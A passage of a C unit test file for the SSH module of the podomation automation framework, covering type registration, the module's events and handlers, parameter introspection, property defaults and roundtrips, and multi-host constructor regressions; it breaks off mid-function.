/*
 * test-ssh-module.c - Unit tests for PodSshModule
 *
 * Copyright (C) 2026
 * SPDX-License-Identifier: AGPL-3.0-or-later
 *
 * This file is part of podomation.
 *
 * Tests cover: type registration, type macros, register, get-name,
 * get-description, supported events (all 6), event count, supported
 * handlers (all 7), handler count, event kind, property defaults,
 * help, config example, activate, unref, unknown handler, multiple
 * instances, parent type, type stable, handler params introspection
 * for all six handler groups, and property roundtrip for all 13
 * GObject properties.
 *
 * NOTE: The SSH module includes <libssh2.h> in its private header, so
 * -lssh2 is needed at link time.  The generic test Makefile rule must
 * add -lssh2 for this target (or the module sources are included
 * directly here and the linker sees the libssh2 symbols via the
 * module's own object).  No libssh2 functions are called at test time
 * (metadata-only tests), so the link is satisfied without a live SSH
 * connection.
 */

#include <podomation.h>
#include <string.h>
#include <glib/gstdio.h>
#include <sys/wait.h>

/*
 * Include the module sources directly so the test compiles as a single
 * translation unit without requiring a separate Makefile rule.
 * Order: source and handler first (they include pod-ssh-private.h
 * which pulls in libssh2), then the main module file.
 */
#include "../modules/ssh/pod-ssh-source.c"
#include "../modules/ssh/pod-ssh-handler.c"
#include "../modules/ssh/pod-ssh-module.c"

/* ------------------------------------------------------------------ */
/* Test: GType registration returns a valid, non-zero type             */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_type_registration(void)
{
	GType type;

	type = pod_ssh_module_get_type();
	g_assert_true(type != G_TYPE_INVALID);
	g_assert_cmpstr(g_type_name(type), ==, "PodSshModule");
}

/* ------------------------------------------------------------------ */
/* Test: POD_IS_SSH_MODULE and interface type macros work              */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_type_macro(void)
{
	PodSshModule *m;

	m = pod_ssh_module_new();
	g_assert_true(POD_IS_SSH_MODULE(m));
	g_assert_true(POD_IS_MODULE(m));
	g_assert_true(POD_IS_EVENT_SOURCE(m));
	g_assert_true(POD_IS_EVENT_HANDLER(m));

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: pod_module_register() returns the correct GType               */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_register(void)
{
	GType type;

	type = pod_module_register();
	g_assert_true(type == POD_TYPE_SSH_MODULE);
}

/* ------------------------------------------------------------------ */
/* Test: get_name returns "ssh"                                        */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_get_name(void)
{
	PodSshModule *m;
	const gchar  *name;

	m    = pod_ssh_module_new();
	name = pod_module_get_name(POD_MODULE(m));
	g_assert_cmpstr(name, ==, "ssh");

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: get_description returns non-NULL, non-empty string            */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_get_description(void)
{
	PodSshModule *m;
	const gchar  *desc;

	m    = pod_ssh_module_new();
	desc = pod_module_get_description(POD_MODULE(m));
	g_assert_nonnull(desc);
	g_assert_true(strlen(desc) > 0);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: get_supported_events enumerates all six expected events       */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_supported_events(void)
{
	PodSshModule       *m;
	const gchar *const *events;
	gboolean found_on_line          = FALSE;
	gboolean found_on_data          = FALSE;
	gboolean found_on_command_exit  = FALSE;
	gboolean found_on_connected     = FALSE;
	gboolean found_on_disconnected  = FALSE;
	gboolean found_on_error         = FALSE;
	gint i;

	m      = pod_ssh_module_new();
	events = pod_event_source_get_supported_events(POD_EVENT_SOURCE(m));
	g_assert_nonnull(events);

	for (i = 0; events[i] != NULL; i++)
	{
		if (g_strcmp0(events[i], "on_line") == 0)
			found_on_line = TRUE;
		else if (g_strcmp0(events[i], "on_data") == 0)
			found_on_data = TRUE;
		else if (g_strcmp0(events[i], "on_command_exit") == 0)
			found_on_command_exit = TRUE;
		else if (g_strcmp0(events[i], "on_connected") == 0)
			found_on_connected = TRUE;
		else if (g_strcmp0(events[i], "on_disconnected") == 0)
			found_on_disconnected = TRUE;
		else if (g_strcmp0(events[i], "on_error") == 0)
			found_on_error = TRUE;
	}

	g_assert_true(found_on_line);
	g_assert_true(found_on_data);
	g_assert_true(found_on_command_exit);
	g_assert_true(found_on_connected);
	g_assert_true(found_on_disconnected);
	g_assert_true(found_on_error);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: supported events count == 6                                   */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_supported_events_count(void)
{
	PodSshModule       *m;
	const gchar *const *events;
	gint                count = 0;

	m      = pod_ssh_module_new();
	events = pod_event_source_get_supported_events(POD_EVENT_SOURCE(m));

	while (events[count] != NULL)
		count++;

	g_assert_cmpint(count, ==, 6);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: get_supported_handlers enumerates all seven expected handlers */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_supported_handlers(void)
{
	PodSshModule       *m;
	const gchar *const *handlers;
	gboolean found_run_command     = FALSE;
	gboolean found_upload_file     = FALSE;
	gboolean found_download_file   = FALSE;
	gboolean found_read_file       = FALSE;
	gboolean found_write_file      = FALSE;
	gboolean found_restart_service = FALSE;
	gboolean found_run_script      = FALSE;
	guint i;

	m        = pod_ssh_module_new();
	handlers = pod_event_handler_get_supported_handlers(POD_EVENT_HANDLER(m));
	g_assert_nonnull(handlers);

	for (i = 0; handlers[i] != NULL; i++)
	{
		if (g_strcmp0(handlers[i], "run_command") == 0)
			found_run_command = TRUE;
		else if (g_strcmp0(handlers[i], "upload_file") == 0)
			found_upload_file = TRUE;
		else if (g_strcmp0(handlers[i], "download_file") == 0)
			found_download_file = TRUE;
		else if (g_strcmp0(handlers[i], "read_file") == 0)
			found_read_file = TRUE;
		else if (g_strcmp0(handlers[i], "write_file") == 0)
			found_write_file = TRUE;
		else if (g_strcmp0(handlers[i], "restart_service") == 0)
			found_restart_service = TRUE;
		else if (g_strcmp0(handlers[i], "run_script") == 0)
			found_run_script = TRUE;
	}

	g_assert_true(found_run_command);
	g_assert_true(found_upload_file);
	g_assert_true(found_download_file);
	g_assert_true(found_read_file);
	g_assert_true(found_write_file);
	g_assert_true(found_restart_service);
	g_assert_true(found_run_script);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: handler count == 7                                            */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_handler_count(void)
{
	PodSshModule       *m;
	const gchar *const *handlers;
	guint               count = 0;

	m        = pod_ssh_module_new();
	handlers = pod_event_handler_get_supported_handlers(POD_EVENT_HANDLER(m));
	g_assert_nonnull(handlers);

	while (handlers[count] != NULL)
		count++;

	g_assert_cmpuint(count, ==, 7);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: get_event_kind returns POD_EVENT_KIND_CUSTOM                  */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_event_kind(void)
{
	PodSshModule *m;
	PodEventKind  kind;

	m    = pod_ssh_module_new();
	kind = pod_event_source_get_event_kind(POD_EVENT_SOURCE(m));
	g_assert_cmpint(kind, ==, POD_EVENT_KIND_CUSTOM);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property defaults - host is NULL                              */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_default_host(void)
{
	PodSshModule *m;
	gchar        *val = NULL;

	m = pod_ssh_module_new();
	g_object_get(m, "host", &val, NULL);
	g_assert_null(val);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property defaults - port is 22                               */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_default_port(void)
{
	PodSshModule *m;
	guint         val = 0;

	m = pod_ssh_module_new();
	g_object_get(m, "port", &val, NULL);
	g_assert_cmpuint(val, ==, 22);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property defaults - user is NULL                             */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_default_user(void)
{
	PodSshModule *m;
	gchar        *val = NULL;

	m = pod_ssh_module_new();
	g_object_get(m, "user", &val, NULL);
	g_assert_null(val);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property defaults - password is NULL                         */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_default_password(void)
{
	PodSshModule *m;
	gchar        *val = NULL;

	m = pod_ssh_module_new();
	g_object_get(m, "password", &val, NULL);
	g_assert_null(val);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property defaults - private-key-file is NULL                 */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_default_private_key_file(void)
{
	PodSshModule *m;
	gchar        *val = NULL;

	m = pod_ssh_module_new();
	g_object_get(m, "private-key-file", &val, NULL);
	g_assert_null(val);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property defaults - public-key-file is NULL                  */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_default_public_key_file(void)
{
	PodSshModule *m;
	gchar        *val = NULL;

	m = pod_ssh_module_new();
	g_object_get(m, "public-key-file", &val, NULL);
	g_assert_null(val);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property defaults - known-hosts-file is NULL                 */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_default_known_hosts_file(void)
{
	PodSshModule *m;
	gchar        *val = NULL;

	m = pod_ssh_module_new();
	g_object_get(m, "known-hosts-file", &val, NULL);
	g_assert_null(val);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property defaults - strict-host-checking is TRUE             */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_default_strict_host_checking(void)
{
	PodSshModule *m;
	gboolean      val = FALSE;

	m = pod_ssh_module_new();
	g_object_get(m, "strict-host-checking", &val, NULL);
	g_assert_true(val);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property defaults - use-agent is TRUE                        */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_default_use_agent(void)
{
	PodSshModule *m;
	gboolean      val = FALSE;

	m = pod_ssh_module_new();
	g_object_get(m, "use-agent", &val, NULL);
	g_assert_true(val);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property defaults - watch-command is NULL                    */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_default_watch_command(void)
{
	PodSshModule *m;
	gchar        *val = NULL;

	m = pod_ssh_module_new();
	g_object_get(m, "watch-command", &val, NULL);
	g_assert_null(val);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property defaults - line-mode is TRUE                        */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_default_line_mode(void)
{
	PodSshModule *m;
	gboolean      val = FALSE;

	m = pod_ssh_module_new();
	g_object_get(m, "line-mode", &val, NULL);
	g_assert_true(val);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property defaults - auto-reconnect is TRUE                   */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_default_auto_reconnect(void)
{
	PodSshModule *m;
	gboolean      val = FALSE;

	m = pod_ssh_module_new();
	g_object_get(m, "auto-reconnect", &val, NULL);
	g_assert_true(val);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property defaults - reconnect-interval is 10                 */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_default_reconnect_interval(void)
{
	PodSshModule *m;
	guint         val = 0;

	m = pod_ssh_module_new();
	g_object_get(m, "reconnect-interval", &val, NULL);
	g_assert_cmpuint(val, ==, 10);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: get_help returns non-NULL, non-empty string                   */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_get_help(void)
{
	PodSshModule *m;
	const gchar  *help;

	m    = pod_ssh_module_new();
	help = pod_module_get_help(POD_MODULE(m));
	g_assert_nonnull(help);
	g_assert_true(strlen(help) > 0);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: get_config_example returns non-NULL, non-empty string         */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_get_config_example(void)
{
	PodSshModule *m;
	const gchar  *example;

	m       = pod_ssh_module_new();
	example = pod_module_get_config_example(POD_MODULE(m));
	g_assert_nonnull(example);
	g_assert_true(strlen(example) > 0);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: activate returns TRUE                                         */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_activate(void)
{
	PodSshModule *m;
	gboolean      result;

	m      = pod_ssh_module_new();
	result = pod_module_activate(POD_MODULE(m));
	g_assert_true(result);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: unref doesn't crash                                           */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_unref(void)
{
	PodSshModule *m;

	m = pod_ssh_module_new();
	g_assert_nonnull(m);
	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: unknown handler logs a warning and returns FALSE              */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_unknown_handler(void)
{
	PodSshModule    *m;
	PodEventHandler *handler;
	GVariant        *result = NULL;
	gboolean         ret;

	m       = pod_ssh_module_new();
	handler = POD_EVENT_HANDLER(m);

	g_test_expect_message("Podomation",
	                      G_LOG_LEVEL_WARNING,
	                      "*unknown handler*");
	ret = pod_event_handler_handle_event(handler, "nonexistent",
	                                     NULL, NULL, &result);
	g_test_assert_expected_messages();
	g_assert_false(ret);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: multiple instances are independent objects                    */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_multiple_instances(void)
{
	PodSshModule *m1;
	PodSshModule *m2;

	m1 = pod_ssh_module_new();
	m2 = pod_ssh_module_new();
	g_assert_true(G_OBJECT(m1) != G_OBJECT(m2));
	g_assert_true(POD_IS_SSH_MODULE(m1));
	g_assert_true(POD_IS_SSH_MODULE(m2));

	g_object_unref(m1);
	g_object_unref(m2);
}

/* ------------------------------------------------------------------ */
/* Test: parent type is PodModule                                      */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_parent_type(void)
{
	GType type;
	GType parent;

	type   = pod_ssh_module_get_type();
	parent = g_type_parent(type);
	g_assert_true(parent == POD_TYPE_MODULE);
}

/* ------------------------------------------------------------------ */
/* Test: repeated get_type calls return the same GType (stable)        */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_type_stable(void)
{
	GType a;
	GType b;

	a = pod_ssh_module_get_type();
	b = pod_ssh_module_get_type();
	g_assert_true(a == b);
}

/* ------------------------------------------------------------------ */
/* Test: handler params introspection - run_command                    */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_handler_params_run_command(void)
{
	PodSshModule              *m;
	const PodHandlerParamInfo *params;
	guint                      n_params = 0;
	gboolean                   found_command = FALSE;
	guint                      i;

	m      = pod_ssh_module_new();
	params = pod_event_handler_get_handler_params(
		POD_EVENT_HANDLER(m), "run_command", &n_params);

	g_assert_nonnull(params);
	g_assert_cmpuint(n_params, ==, 1);

	for (i = 0; i < n_params; i++)
	{
		if (g_strcmp0(params[i].name, "command") == 0)
		{
			found_command = TRUE;
			g_assert_cmpstr(params[i].type_name, ==, "string");
			g_assert_true(params[i].required);
			g_assert_nonnull(params[i].description);
		}
	}

	g_assert_true(found_command);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: handler params introspection - upload_file                    */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_handler_params_upload_file(void)
{
	PodSshModule              *m;
	const PodHandlerParamInfo *params;
	guint                      n_params = 0;
	gboolean                   found_local_path  = FALSE;
	gboolean                   found_remote_path = FALSE;
	guint                      i;

	m      = pod_ssh_module_new();
	params = pod_event_handler_get_handler_params(
		POD_EVENT_HANDLER(m), "upload_file", &n_params);

	g_assert_nonnull(params);
	g_assert_cmpuint(n_params, ==, 2);

	for (i = 0; i < n_params; i++)
	{
		if (g_strcmp0(params[i].name, "local_path") == 0)
		{
			found_local_path = TRUE;
			g_assert_cmpstr(params[i].type_name, ==, "string");
			g_assert_true(params[i].required);
		}
		else if (g_strcmp0(params[i].name, "remote_path") == 0)
		{
			found_remote_path = TRUE;
			g_assert_cmpstr(params[i].type_name, ==, "string");
			g_assert_true(params[i].required);
		}
	}

	g_assert_true(found_local_path);
	g_assert_true(found_remote_path);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: handler params introspection - download_file (shares table)   */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_handler_params_download_file(void)
{
	PodSshModule              *m;
	const PodHandlerParamInfo *params;
	guint                      n_params = 0;
	gboolean                   found_local_path  = FALSE;
	gboolean                   found_remote_path = FALSE;
	guint                      i;

	m      = pod_ssh_module_new();
	params = pod_event_handler_get_handler_params(
		POD_EVENT_HANDLER(m), "download_file", &n_params);

	g_assert_nonnull(params);
	g_assert_cmpuint(n_params, ==, 2);

	for (i = 0; i < n_params; i++)
	{
		if (g_strcmp0(params[i].name, "local_path") == 0)
		{
			found_local_path = TRUE;
			g_assert_cmpstr(params[i].type_name, ==, "string");
			g_assert_true(params[i].required);
		}
		else if (g_strcmp0(params[i].name, "remote_path") == 0)
		{
			found_remote_path = TRUE;
			g_assert_cmpstr(params[i].type_name, ==, "string");
			g_assert_true(params[i].required);
		}
	}

	g_assert_true(found_local_path);
	g_assert_true(found_remote_path);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: handler params introspection - read_file                      */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_handler_params_read_file(void)
{
	PodSshModule              *m;
	const PodHandlerParamInfo *params;
	guint                      n_params = 0;
	gboolean                   found_remote_path = FALSE;
	guint                      i;

	m      = pod_ssh_module_new();
	params = pod_event_handler_get_handler_params(
		POD_EVENT_HANDLER(m), "read_file", &n_params);

	g_assert_nonnull(params);
	g_assert_cmpuint(n_params, ==, 1);

	for (i = 0; i < n_params; i++)
	{
		if (g_strcmp0(params[i].name, "remote_path") == 0)
		{
			found_remote_path = TRUE;
			g_assert_cmpstr(params[i].type_name, ==, "string");
			g_assert_true(params[i].required);
			g_assert_nonnull(params[i].description);
		}
	}

	g_assert_true(found_remote_path);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: handler params introspection - write_file                     */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_handler_params_write_file(void)
{
	PodSshModule              *m;
	const PodHandlerParamInfo *params;
	guint                      n_params = 0;
	gboolean                   found_remote_path = FALSE;
	gboolean                   found_content     = FALSE;
	gboolean                   found_mode        = FALSE;
	guint                      i;

	m      = pod_ssh_module_new();
	params = pod_event_handler_get_handler_params(
		POD_EVENT_HANDLER(m), "write_file", &n_params);

	g_assert_nonnull(params);
	g_assert_cmpuint(n_params, ==, 3);

	for (i = 0; i < n_params; i++)
	{
		if (g_strcmp0(params[i].name, "remote_path") == 0)
		{
			found_remote_path = TRUE;
			g_assert_cmpstr(params[i].type_name, ==, "string");
			g_assert_true(params[i].required);
		}
		else if (g_strcmp0(params[i].name, "content") == 0)
		{
			found_content = TRUE;
			g_assert_cmpstr(params[i].type_name, ==, "string");
			g_assert_true(params[i].required);
		}
		else if (g_strcmp0(params[i].name, "mode") == 0)
		{
			found_mode = TRUE;
			g_assert_cmpstr(params[i].type_name, ==, "integer");
			g_assert_false(params[i].required);
		}
	}

	g_assert_true(found_remote_path);
	g_assert_true(found_content);
	g_assert_true(found_mode);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: handler params introspection - restart_service               */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_handler_params_restart_service(void)
{
	PodSshModule              *m;
	const PodHandlerParamInfo *params;
	guint                      n_params = 0;
	gboolean                   found_service = FALSE;
	guint                      i;

	m      = pod_ssh_module_new();
	params = pod_event_handler_get_handler_params(
		POD_EVENT_HANDLER(m), "restart_service", &n_params);

	g_assert_nonnull(params);
	g_assert_cmpuint(n_params, ==, 1);

	for (i = 0; i < n_params; i++)
	{
		if (g_strcmp0(params[i].name, "service") == 0)
		{
			found_service = TRUE;
			g_assert_cmpstr(params[i].type_name, ==, "string");
			g_assert_true(params[i].required);
			g_assert_nonnull(params[i].description);
		}
	}

	g_assert_true(found_service);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: handler params introspection - run_script                     */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_handler_params_run_script(void)
{
	PodSshModule              *m;
	const PodHandlerParamInfo *params;
	guint                      n_params = 0;
	gboolean                   found_script      = FALSE;
	gboolean                   found_interpreter = FALSE;
	guint                      i;

	m      = pod_ssh_module_new();
	params = pod_event_handler_get_handler_params(
		POD_EVENT_HANDLER(m), "run_script", &n_params);

	g_assert_nonnull(params);
	g_assert_cmpuint(n_params, ==, 2);

	for (i = 0; i < n_params; i++)
	{
		if (g_strcmp0(params[i].name, "script") == 0)
		{
			found_script = TRUE;
			g_assert_cmpstr(params[i].type_name, ==, "string");
			g_assert_true(params[i].required);
		}
		else if (g_strcmp0(params[i].name, "interpreter") == 0)
		{
			found_interpreter = TRUE;
			g_assert_cmpstr(params[i].type_name, ==, "string");
			g_assert_false(params[i].required);
		}
	}

	g_assert_true(found_script);
	g_assert_true(found_interpreter);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: handler params introspection - unknown handler yields NULL    */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_handler_params_unknown(void)
{
	PodSshModule              *m;
	const PodHandlerParamInfo *params;
	guint                      n_params = 99;

	m      = pod_ssh_module_new();
	params = pod_event_handler_get_handler_params(
		POD_EVENT_HANDLER(m), "nonexistent_handler", &n_params);

	g_assert_null(params);
	g_assert_cmpuint(n_params, ==, 0);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property roundtrip - host write then read                     */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_roundtrip_host(void)
{
	PodSshModule *m;
	gchar        *val = NULL;

	m = pod_ssh_module_new();
	g_object_set(m, "host", "192.168.1.99", NULL);
	g_object_get(m, "host", &val, NULL);
	g_assert_cmpstr(val, ==, "192.168.1.99");
	g_free(val);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property roundtrip - port write then read                     */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_roundtrip_port(void)
{
	PodSshModule *m;
	guint         val = 0;

	m = pod_ssh_module_new();
	g_object_set(m, "port", (guint)2222, NULL);
	g_object_get(m, "port", &val, NULL);
	g_assert_cmpuint(val, ==, 2222);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property roundtrip - user write then read                     */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_roundtrip_user(void)
{
	PodSshModule *m;
	gchar        *val = NULL;

	m = pod_ssh_module_new();
	g_object_set(m, "user", "deploy", NULL);
	g_object_get(m, "user", &val, NULL);
	g_assert_cmpstr(val, ==, "deploy");
	g_free(val);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property roundtrip - password write then read                 */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_roundtrip_password(void)
{
	PodSshModule *m;
	gchar        *val = NULL;

	m = pod_ssh_module_new();
	g_object_set(m, "password", "s3cr3t", NULL);
	g_object_get(m, "password", &val, NULL);
	g_assert_cmpstr(val, ==, "s3cr3t");
	g_free(val);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property roundtrip - private-key-file write then read         */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_roundtrip_private_key_file(void)
{
	PodSshModule *m;
	gchar        *val = NULL;

	m = pod_ssh_module_new();
	g_object_set(m, "private-key-file", "/home/user/.ssh/id_ed25519", NULL);
	g_object_get(m, "private-key-file", &val, NULL);
	g_assert_cmpstr(val, ==, "/home/user/.ssh/id_ed25519");
	g_free(val);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property roundtrip - public-key-file write then read          */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_roundtrip_public_key_file(void)
{
	PodSshModule *m;
	gchar        *val = NULL;

	m = pod_ssh_module_new();
	g_object_set(m, "public-key-file", "/home/user/.ssh/id_ed25519.pub", NULL);
	g_object_get(m, "public-key-file", &val, NULL);
	g_assert_cmpstr(val, ==, "/home/user/.ssh/id_ed25519.pub");
	g_free(val);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property roundtrip - known-hosts-file write then read         */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_roundtrip_known_hosts_file(void)
{
	PodSshModule *m;
	gchar        *val = NULL;

	m = pod_ssh_module_new();
	g_object_set(m, "known-hosts-file", "/etc/ssh/known_hosts", NULL);
	g_object_get(m, "known-hosts-file", &val, NULL);
	g_assert_cmpstr(val, ==, "/etc/ssh/known_hosts");
	g_free(val);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property roundtrip - strict-host-checking write then read     */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_roundtrip_strict_host_checking(void)
{
	PodSshModule *m;
	gboolean      val = TRUE;

	m = pod_ssh_module_new();
	g_object_set(m, "strict-host-checking", FALSE, NULL);
	g_object_get(m, "strict-host-checking", &val, NULL);
	g_assert_false(val);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property roundtrip - use-agent write then read                */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_roundtrip_use_agent(void)
{
	PodSshModule *m;
	gboolean      val = TRUE;

	m = pod_ssh_module_new();
	g_object_set(m, "use-agent", FALSE, NULL);
	g_object_get(m, "use-agent", &val, NULL);
	g_assert_false(val);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property roundtrip - watch-command write then read            */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_roundtrip_watch_command(void)
{
	PodSshModule *m;
	gchar        *val = NULL;

	m = pod_ssh_module_new();
	g_object_set(m, "watch-command", "tail -f /var/log/syslog", NULL);
	g_object_get(m, "watch-command", &val, NULL);
	g_assert_cmpstr(val, ==, "tail -f /var/log/syslog");
	g_free(val);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property roundtrip - line-mode write then read                */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_roundtrip_line_mode(void)
{
	PodSshModule *m;
	gboolean      val = TRUE;

	m = pod_ssh_module_new();
	g_object_set(m, "line-mode", FALSE, NULL);
	g_object_get(m, "line-mode", &val, NULL);
	g_assert_false(val);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property roundtrip - auto-reconnect write then read           */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_roundtrip_auto_reconnect(void)
{
	PodSshModule *m;
	gboolean      val = TRUE;

	m = pod_ssh_module_new();
	g_object_set(m, "auto-reconnect", FALSE, NULL);
	g_object_get(m, "auto-reconnect", &val, NULL);
	g_assert_false(val);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Test: property roundtrip - reconnect-interval write then read       */
/* ------------------------------------------------------------------ */

static void
test_ssh_module_property_roundtrip_reconnect_interval(void)
{
	PodSshModule *m;
	guint         val = 0;

	m = pod_ssh_module_new();
	g_object_set(m, "reconnect-interval", (guint)30, NULL);
	g_object_get(m, "reconnect-interval", &val, NULL);
	g_assert_cmpuint(val, ==, 30);

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Multi-host support                                                  */
/*                                                                     */
/* The module used to inherit a single host from the module-level      */
/* `ssh:` config for every pod: create_instance was not overridden, so */
/* the base class default discarded the constructor arguments and      */
/* ssh->new("some-host") silently pointed at the configured host       */
/* instead. An engine could therefore address exactly one machine no   */
/* matter how many ssh pods were declared.                             */
/* ------------------------------------------------------------------ */

/* Build the positional argument array the engine hands to create_instance. */
static GPtrArray *
ssh_test_ctor_args(const gchar *host,
                   const gchar *user,
                   const gchar *port,
                   const gchar *key_file)
{
	GPtrArray *args = g_ptr_array_new_with_free_func(g_free);

	g_ptr_array_add(args, g_strdup(host     != NULL ? host     : ""));
	g_ptr_array_add(args, g_strdup(user     != NULL ? user     : ""));
	g_ptr_array_add(args, g_strdup(port     != NULL ? port     : ""));
	g_ptr_array_add(args, g_strdup(key_file != NULL ? key_file : ""));

	return args;
}

static void
test_ssh_module_ctor_sets_host(void)
{
	PodSshModule *template_mod;
	PodModule    *instance;
	GPtrArray    *args;
	gchar        *host = NULL;

	template_mod = pod_ssh_module_new();
	args = ssh_test_ctor_args("nas-backup", NULL, NULL, NULL);

	instance = pod_module_create_instance(POD_MODULE(template_mod),
	                                      "new", args);
	g_assert_nonnull(instance);

	g_object_get(instance, "host", &host, NULL);
	g_assert_cmpstr(host, ==, "nas-backup");

	g_free(host);
	g_ptr_array_unref(args);
	g_object_unref(instance);
	g_object_unref(template_mod);
}

/* The regression itself: distinct pods must reach distinct hosts. */
static void
test_ssh_module_ctor_distinct_hosts(void)
{
	PodSshModule *template_mod;
	const gchar  *hosts[] = { "pub-apps", "nas-backup", "nas-helsinki" };
	PodModule    *instances[3];
	guint         i;

	template_mod = pod_ssh_module_new();

	for (i = 0; i < G_N_ELEMENTS(hosts); i++)
	{
		GPtrArray *args = ssh_test_ctor_args(hosts[i], NULL, NULL, NULL);

		instances[i] = pod_module_create_instance(POD_MODULE(template_mod),
		                                          "new", args);
		g_assert_nonnull(instances[i]);
		g_ptr_array_unref(args);
	}

	for (i = 0; i < G_N_ELEMENTS(hosts); i++)
	{
		gchar *host = NULL;

		g_object_get(instances[i], "host", &host, NULL);
		g_assert_cmpstr(host, ==, hosts[i]);
		g_free(host);
	}

	/* Separate objects, not aliases of the template. */
	g_assert_true(instances[0] != instances[1]);
	g_assert_true(instances[1] != instances[2]);
	g_assert_true(instances[0] != POD_MODULE(template_mod));

	for (i = 0; i < G_N_ELEMENTS(hosts); i++)
		g_object_unref(instances[i]);

	g_object_unref(template_mod);
}

/* Module-level config supplies defaults; the constructor overrides them. */
static void
test_ssh_module_ctor_inherits_defaults(void)
{
